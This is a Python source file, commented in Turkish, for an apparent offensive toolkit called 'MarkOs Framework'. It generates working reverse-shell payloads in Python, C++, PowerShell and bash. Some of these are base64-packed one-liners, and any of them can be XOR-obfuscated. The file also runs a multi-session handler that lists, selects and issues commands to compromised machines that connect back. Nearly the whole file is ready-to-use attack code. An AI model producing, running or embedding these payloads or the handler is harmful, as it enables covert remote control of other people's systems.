#!/usr/bin/env python3
# =====================================================================
# MarkOs Framework v4.0
# Amaç     : Payload Üretici + Reverse Shell Handler + Encoder
# Ekosistem: MarkOs Security Ecosystem (c) 2026
# Kullanım : python3 markos.py
# =====================================================================

import os
import sys
import json
import socket
import base64
import threading
import subprocess
from datetime import datetime
from colorama import Fore, Style, init

try:
    init(autoreset=True)
    YESIL   = Fore.GREEN + Style.BRIGHT
    KIRMIZI = Fore.RED + Style.BRIGHT
    SARI    = Fore.YELLOW + Style.BRIGHT
    MAVI    = Fore.BLUE + Style.BRIGHT
    SIFIR   = Style.RESET_ALL
except Exception:
    YESIL = KIRMIZI = SARI = MAVI = SIFIR = ""

CONFIG_FILE = "markos_config.json"

# =====================================================================
# 1. PAYLOAD ÜRETİCİ MODÜLÜ
# =====================================================================
class PayloadGenerator:
    """Farklı platformlar için reverse shell payload'ları üretir."""

    PAYLOADS = {
        "1": ("python/python_reverse_tcp", "Python reverse TCP shell (base64 kodlanmış)"),
        "2": ("python/python_stageless_raw", "Ham Python reverse shell (kaynak kod)"),
        "3": ("linux/cpp_reverse_tcp", "Native C++ Linux payload (kaynak kod)"),
        "4": ("windows/powershell_reverse_tcp", "PowerShell reverse shell (.ps1)"),
        "5": ("bash/bash_reverse_tcp", "Basit Bash reverse shell"),
    }

    @staticmethod
    def banner_payload(ip, port):
        return f"\n[*] LHOST={ip}  LPORT={port}\n"

    # --- Python payload ---
    @staticmethod
    def python_reverse_raw(ip, port):
        code = (
            "import socket,subprocess,os,threading\n"
            "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)\n"
            f"s.connect(('{ip}',{port}))\n"
            "os.dup2(s.fileno(),0)\n"
            "os.dup2(s.fileno(),1)\n"
            "os.dup2(s.fileno(),2)\n"
            "subprocess.call(['/bin/sh','-i'])\n"
        )
        return code

    @classmethod
    def python_reverse_b64(cls, ip, port):
        raw = cls.python_reverse_raw(ip, port)
        encoded = base64.b64encode(raw.encode()).decode()
        one_liner = (
            f"python3 -c \"import base64;exec(base64.b64decode('{encoded}').decode())\""
        )
        return one_liner

    # --- C++ payload ---
    @staticmethod
    def cpp_reverse(ip, port):
        return f"""// MarkOs Native C++ Reverse TCP Payload
// Derleme: g++ payload.cpp -o payload -std=c++11 -pthread
#include <iostream>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <signal.h>

int main() {{
    signal(SIGPIPE, SIG_IGN);
    int sock;
    struct sockaddr_in server;

    while (true) {{
        sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock < 0) {{ sleep(5); continue; }}

        server.sin_family = AF_INET;
        server.sin_addr.s_addr = inet_addr("{ip}");
        server.sin_port = htons({port});

        if (connect(sock, (struct sockaddr *)&server, sizeof(server)) == 0) {{
            dup2(sock, 0);
            dup2(sock, 1);
            dup2(sock, 2);
            char *const argv[] = {{(char *)"/bin/sh", (char *)"-i", NULL}};
            execve(argv[0], argv, NULL);
        }}
        close(sock);
        sleep(10);  // Bağlantı koparsa 10 sn sonra tekrar dene (stageless davranış)
    }}
    return 0;
}}
"""

    # --- PowerShell payload ---
    @staticmethod
    def powershell_reverse(ip, port):
        return f"""$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port})
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535 | % {{0}}
while (($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {{
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i)
    $sendback = (iex $data 2>&1 | Out-String)
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte,0,$sendbyte.Length)
    $stream.Flush()
}}
$client.Close()
"""

    # --- Bash payload ---
    @staticmethod
    def bash_reverse(ip, port):
        return f"bash -i >& /dev/tcp/{ip}/{port} 0>&1"

    # --- XOR Encoder ---
    @staticmethod
    def xor_encode(data: bytes, key: str) -> bytes:
        return bytes(b ^ ord(key[i % len(key)]) for i, b in enumerate(data))

    # --- Üretici ana fonksiyonu ---
    @classmethod
    def generate(cls, payload_id: str, ip: str, port: int, xor_key: str = None):
        if payload_id not in cls.PAYLOADS:
            raise ValueError("Geçersiz payload ID")

        name = cls.PAYLOADS[payload_id][0]
        out = {}

        if "python_reverse_tcp" in name:
            out["content"] = cls.python_reverse_b64(ip, port)
            out["ext"] = "txt"
        elif "python_stageless_raw" in name:
            out["content"] = cls.python_reverse_raw(ip, port)
            out["ext"] = "py"
        elif "cpp" in name:
            out["content"] = cls.cpp_reverse(ip, port)
            out["ext"] = "cpp"
        elif "powershell" in name:
            out["content"] = cls.powershell_reverse(ip, port)
            out["ext"] = "ps1"
        elif "bash" in name:
            out["content"] = cls.bash_reverse(ip, port)
            out["ext"] = "sh"

        if xor_key:
            encoded = cls.xor_encode(out["content"].encode(), xor_key)
            out["content"] = base64.b64encode(encoded).decode()
            out["ext"] += ".xor.b64"

        return out


# =====================================================================
# 2. HANDLER (MULTI-HANDLER) MODÜLÜ
# =====================================================================
class SessionHandler:
    """Dinleyici: gelen bağlantıları oturum olarak yönetir."""

    def __init__(self, lhost: str, lport: int):
        self.lhost = lhost
        self.lport = lport
        self.sessions = {}
        self.session_counter = 0
        self.server = None
        self.running = True

    def _accept_loop(self):
        while self.running:
            try:
                client, addr = self.server.accept()
                self.session_counter += 1
                sid = self.session_counter
                self.sessions[sid] = {"socket": client, "addr": addr, "connected": datetime.now()}
                print(SARI + f"\n[+] Oturum açıldı! #{sid} <- {addr[0]}:{addr[1]}  (sessions {sid} yazın)")
                print(MAVI + f"markos > {SIFIR}", end="", flush=True)
            except OSError:
                break

    def start(self):
        try:
            self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server.bind((self.lhost, self.lport))
            self.server.listen(10)
            self.server.settimeout(1)
        except OSError as e:
            print(KIRMIZI + f"[-] {self.lhost}:{self.lport} dinlemeye alınamadı: {e}")
            return False

        print(YESIL + f"[*] Handler başladı: {self.lhost}:{self.lport} dinleniyor...")
        threading.Thread(target=self._accept_loop, daemon=True).start()

        # Komut döngüsü
        while self.running:
            try:
                cmd = input(MAVI + "markos > " + SIFIR).strip()
            except (EOFError, KeyboardInterrupt):
                break

            if not cmd:
                continue

            if cmd == "sessions":
                if not self.sessions:
                    print(SARI + "[i] Aktif oturum yok.")
                for sid, s in self.sessions.items():
                    print(f"    #{sid}  {s['addr'][0]}:{s['addr'][1]}  ({s['connected']:%H:%M:%S})")

            elif cmd.startswith("interact "):
                try:
                    sid = int(cmd.split()[1])
                    self._interact(sid)
                except (ValueError, KeyError):
                    print(KIRMIZI + "[-] Geçersiz oturum numarası.")

            elif cmd == "exit":
                self.running = False
                print(SARI + "[*] Handler kapatılıyor...")

            elif cmd == "help":
                print("  sessions          -> aktif oturumları listele")
                print("  interact <id>     -> oturuma bağlan")
                print("  exit              -> handler'ı kapat")

            else:
                print(SARI + f"[?] Bilinmeyen komut: {cmd} (help yazın)")

        self.server.close()
        for s in self.sessions.values():
            s["socket"].close()
        return True

    def _interact(self, sid):
        sock = self.sessions[sid]["socket"]
        print(YESIL + f"[*] Oturum #{sid} etkileşimli mod (çıkış: 'background')")
        while True:
            try:
                komut = input(SARI + f"session {sid} > " + SIFIR).strip()
            except (EOFError, KeyboardInterrupt):
                break
            if komut == "background":
                break
            if not komut:
                continue
            try:
                sock.send((komut + "\n").encode())
                sock.settimeout(2)
                data = b""
                while True:
                    try:
                        chunk = sock.recv(4096)
                        if not chunk:
                            break
                        data += chunk
                    except socket.timeout:
                        break
                print(data.decode(errors="replace"))
            except OSError:
                print(KIRMIZI + f"[-] Oturum #{sid} koptu.")
                del self.sessions[sid]
                break


# =====================================================================
# 3. YARDIMCI FONKSİYONLAR & ANA AKIŞ
# =====================================================================
def load_config():
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE) as f:
                return json.load(f)
        except (json.JSONDecodeError, IOError):
            pass
    return {}

def save_config(cfg):
    with open(CONFIG_FILE, "w") as f:
        json.dump(cfg, f, indent=2)

def ask(prompt, default=""):
    val = input(prompt).strip()
    return val if val else default

def menu_payload_uretici(cfg):
    print(MAVI + "\n--- Payload Üretici ---" + SIFIR)
    for k, (name, desc) in PayloadGenerator.PAYLOADS.items():
        print(f"  {k}) {name:<32} {desc}")

    secim = ask("Payload seçin > ", "1")
    if secim not in PayloadGenerator.PAYLOADS:
        print(KIRMIZI + "[-] Geçersiz seçim.")
        return

    ip   = ask("LHOST > ", cfg.get("lhost", "127.0.0.1"))
    port = int(ask("LPORT > ", cfg.get("lport", "4444")) or 4444)
    xor  = ask("XOR anahtarı (boş = kodlama yok) > ")

    try:
        result = PayloadGenerator.generate(secim, ip, port, xor or None)
    except ValueError as e:
        print(KIRMIZI + f"[-] {e}")
        return

    fname = ask("Çıktı dosyası adı > ", f"payload.{result['ext']}")
    try:
        with open(fname, "w") as f:
            f.write(result["content"])
        print(YESIL + f"[+] Payload yazıldı: {os.path.abspath(fname)}")
        cfg.update({"lhost": ip, "lport": port})
        save_config(cfg)
    except IOError as e:
        print(KIRMIZI + f"[-] Dosya yazılamadı: {e}")

def menu_handler():
    print(MAVI + "\n--- Multi-Handler ---" + SIFIR)
    cfg = load_config()
    lhost = ask(f"LHOST [{cfg.get('lhost', '0.0.0.0')}] > ", cfg.get("lhost", "0.0.0.0"))
    lport = int(ask(f"LPORT [{cfg.get('lport', 4444)}] > ", cfg.get("lport", 4444)) or 4444)
    handler = SessionHandler(lhost, lport)
    handler.start()

def banner():
    print(YESIL + r"""
  ____             _____          _
 |  _ \ __ _ _ __ |  ___|__  _ __| | __ _ _   _
 | |_) / _` | '_ \| |_ / _ \| '__| |/ _` | | | |
 |  _ < (_| | | | |  _| (_) | |  | | (_| | |_| |
 |_| \_\__,_|_| |_|_|  \___/|_|  |_|\__,_|\__, |
                                          |___/  v4.0
""" + SIFIR)
    print(f"   MarkOs Framework | {datetime.now():%Y-%m-%d %H:%M}")

def main():
    banner()
    while True:
        print(f"""
{MAVI}Ana Menü:{SIFIR}
  1) Payload Üretici
  2) Multi-Handler (Dinleyici)
  3) Çıkış""")
        secim = input("Seçiminiz > ").strip()

        if secim == "1":
            menu_payload_uretici(load_config())
        elif secim == "2":
            menu_handler()
        elif secim == "3":
            print(SARI + "[*] Görüşürüz.")
            sys.exit(0)
        else:
            print(KIRMIZI + "[-] Geçersiz seçim.")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(SIFIR + "\n[*] Kullanıcı tarafından kesildi.")
